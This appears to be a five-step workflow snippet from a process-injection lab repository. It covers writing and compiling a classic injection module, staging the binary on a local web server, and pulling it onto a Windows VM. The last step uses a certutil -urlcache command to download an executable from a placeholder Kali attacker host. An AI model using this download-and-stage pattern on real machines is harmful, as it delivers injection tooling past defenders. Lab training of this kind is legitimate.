# 1. Write code in the right module dir
vim modules/04_process_injection/01_classic/classic_inject.cpp

# 2. Compile
./scripts/build.sh modules/04_process_injection/01_classic/classic_inject.cpp

# 3. Stage it for the VM
./scripts/stage.sh build/debug/classic_inject.exe

# 4. Start the server
./www/serve.sh

# 5. On Windows VM — pull it down
certutil -urlcache -split -f http://KALI_IP:8080/bins/classic_inject.exe classic_inject.exe
